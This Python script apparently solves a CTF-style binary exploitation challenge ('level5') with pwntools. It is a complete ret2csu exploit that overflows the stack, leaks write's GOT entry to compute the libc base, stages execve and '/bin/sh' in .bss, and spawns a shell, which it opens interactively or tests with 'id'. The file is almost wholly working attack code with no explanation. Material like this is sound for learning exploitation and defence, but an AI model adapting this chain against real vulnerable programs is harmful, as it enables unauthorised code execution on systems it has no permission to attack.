from pathlib import Path
import sys
from pwn import *

base = Path(__file__).resolve().parent
elf = ELF(str(base / "level5"), checksec=False)
context.binary = elf
context.arch = "amd64"

io = process(str(base / "level5"))
maps = Path(f"/proc/{io.pid}/maps").read_text().splitlines()
libc_path = next(line.split()[-1] for line in maps if line.rstrip().endswith("libc.so.6"))
libc = ELF(libc_path, checksec=False)

write_got = elf.got["write"]
read_got = elf.got["read"]
main_addr = elf.sym["main"]
bss = elf.bss() + 0x500
csu_call = 0x400600
csu_pop = 0x40061A
ret_gadget = 0x400624
offset = 0x88


def csu_call_payload(func_ptr, rdi, rsi, rdx, ret_addr):
    data = b"A" * offset + p64(ret_gadget) + p64(csu_pop)
    data += p64(0) + p64(1) + p64(func_ptr)
    data += p64(rdx) + p64(rsi) + p64(rdi) + p64(csu_call)
    data += b"B" * 0x38 + p64(ret_gadget) + p64(ret_addr)
    return data


io.recvuntil(b"Hello, World\n")
io.send(csu_call_payload(write_got, 1, write_got, 8, main_addr))
write_addr = u64(io.recvn(8))
libc.address = write_addr - libc.sym["write"]
log.success(f"write: {hex(write_addr)}")
log.success(f"libc: {hex(libc.address)}")
log.success(f"execve: {hex(libc.sym['execve'])}")

io.recvuntil(b"Hello, World\n")
io.send(csu_call_payload(read_got, 0, bss, 32, main_addr))
sleep(0.2)
argv = p64(bss + 8) + p64(0)
data = p64(libc.sym["execve"]) + b"/bin/sh\x00" + argv
io.send(data.ljust(32, b"\x00"))

io.recvuntil(b"Hello, World\n")
io.send(csu_call_payload(bss, bss + 8, bss + 16, 0, main_addr))
if "--check" in sys.argv[1:]:
    sleep(0.2)
    io.sendline(b"echo RET2CSU_OK; id; exit")
    print(io.recvall(timeout=3).decode(errors="replace"))
else:
    io.interactive()
